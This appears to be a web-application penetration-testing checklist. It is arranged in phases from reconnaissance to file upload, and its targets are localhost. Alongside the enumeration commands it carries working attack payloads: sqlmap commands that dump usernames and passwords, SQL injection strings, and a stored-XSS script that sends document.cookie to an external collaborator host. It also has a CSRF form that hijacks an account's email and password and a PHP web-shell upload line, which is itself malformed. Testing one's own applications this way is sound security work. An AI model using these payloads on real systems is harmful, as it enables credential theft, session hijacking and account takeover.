### **Phase 1: Reconnaissance & Information Gathering**
| S.no | Vulnerability                                                                         |
| ---- | ------------------------------------------------------------------------------------- |
| 1    | Information Disclosure / Banner Grabbing                                              |
| 2    | Vulnerable & Outdated Components                                                      |
| 3    | Vulnerable JavaScript Libraries                                                       |
| 4    | Server IP Exposed (Potential WAF Bypass)                                              |
| 5    | Enabled Directory Listing , upload file using put method, sensitive data been exposed |
- Wappalyzer browser extension
- Retire.js browser extension
- ffuf CLI tool
```
ffuf -u https://localhost:8880/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403 -t 50
```
- gobuster CLI tool
```
gobuster dir -u https://127.0.0.1:8880/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -k
```
- feroxbuster CLI tool
```
feroxbuster -u https://localhost:8880/ -w /usr/share/seclists/Discovery/Web-Content/common.txt --insecure
```
### **Phase 2: Server & Security Configuration Testing**
| S.no | Vulnerability                                    |
| ---- | ------------------------------------------------ |
| 6    | HTTP Response Status Code Mismatch               |
| 7    | Server Confusion (Wrong HTTP Method)             |
| 8    | Missing Security Headers                         |
| 9    | Verbose Error Handling / Improper Error Handling |
| 10   | Debug Mode Enabled                               |
| 11   | Improper Exception Handling                      |
- shcheck CLI tool
```
shcheck.py https://localhost:8880 -d
```
### **Phase 3: SSL/TLS & Communication Security**
| S.no | Vulnerability                          |
| ---- | -------------------------------------- |
| 12   | Unencrypted Communication              |
| 13   | Missing HSTS Header / SSL Not Enforced |
| 14   | Vulnerable SSL/TLS Version             |
- sslscan
```
sslscan https://localhost:8880
```
### **Phase 4: Authentication & Account Security Testing**
| S.no | Vulnerability                       |
| ---- | ----------------------------------- |
| 15   | Username Enumeration                |
| 16   | Phone Number Enumeration            |
| 17   | SQL Injection (Login Functionality) |
| 18   | CAPTCHA Bypass                      |
| 19   | Missing Rate Limiting               |
| 20   | Password Policy Reinforcement       |
| 21   | Password Reset Without Old Password |
| 22   | Post Reset Session Behavior         |
| 23   | OTP Bypass                          |
- SQL map
```
sqlmap -r /home/kali/Desktop/response.txt --current-db --batch
sqlmap -r /home/kali/Desktop/response.txt --dbms=sqlite --tables --batch
sqlmap -r /home/kali/Desktop/response.txt --dbms=sqlite -T users --columns --batch
sqlmap -r /home/kali/Desktop/response.txt --dbms=sqlite -T users -C username,password --dump --batch
```
- SQL manual
```
' OR 1 = 1 --
' OR 1 = 2 --
' ORDER BY 5 --
' UNION SELECT NULL,NULL,NULL,NULL,NULL --
```
### **Phase 5: Session Management Testing**
| S.no | Vulnerability                              |
| ---- | ------------------------------------------ |
| 24   | Missing HTTPOnly, Same Site & Secure Flags |
| 25   | Session ID store in local storage          |
| 26   | Predictable or Weak Session IDs            |
| 27   | Session Fixation                           |
| 28   | Missing Session Expiry                     |
| 29   | Session Not Invalidated on Logout          |
| 30   | Session Reuse Across Users                 |
### **Phase 6: Input Validation & Injection Testing**
| S.no | Vulnerability              |
| ---- | -------------------------- |
| 31   | SQL Injection              |
| 32   | Cross-Site Scripting (XSS) |
- Reflected XSS (Use stored XSS payload in URL and share with victim)
```
"><script>alert('You are hacked!')</script>

<svg onload=alert(1)>
```
- Stored XSS (Cookie stealing)
```
"><script>
fetch('http://fk36qcfh4sd081zfl8cgih04kvqmec21.oastify.com', {
method: 'POST',
mode: 'no-cors',
body:document.cookie
});
</script>
```
### **Phase 7: Authorization & Business Logic Testing**
| S.no | Vulnerability        |
| ---- | -------------------- |
| 33   | IDOR                 |
| 34   | CSRF Attack          |
| 35   | Weak password policy |
- CSRF payload
```
<form action="https://localhost:8880/dashboard/update-profile" method="POST">
  <input type="hidden" name="full&#95;name" value="Attacker" />
  <input type="hidden" name="email" value="attacker@gmail.com" />
  <input type="hidden" name="phone" value="" />
  <input type="hidden" name="address" value="" />
  <input type="hidden" name="new&#95;password" value="attacker" />
  <input type="submit" value="Submit request" />
</form>
<script>
  history.pushState('', '', '/');
  document.forms[0].submit();
</script>
```
### **Phase 8: Advanced Vulnerability Testing**
| S.no | Vulnerability             |
| ---- | ------------------------- |
| 36   | SSRF Attack               |
| 37   | File Upload Vulnerability |
- Blind SSRF
	Use burp suite collaborator, copy URL from their and paste it into the website input field
- File upload (PHP)
```
filename: image.php
Content-Type: application/x-php

<?php execute($_GET('cmd')); ?>
```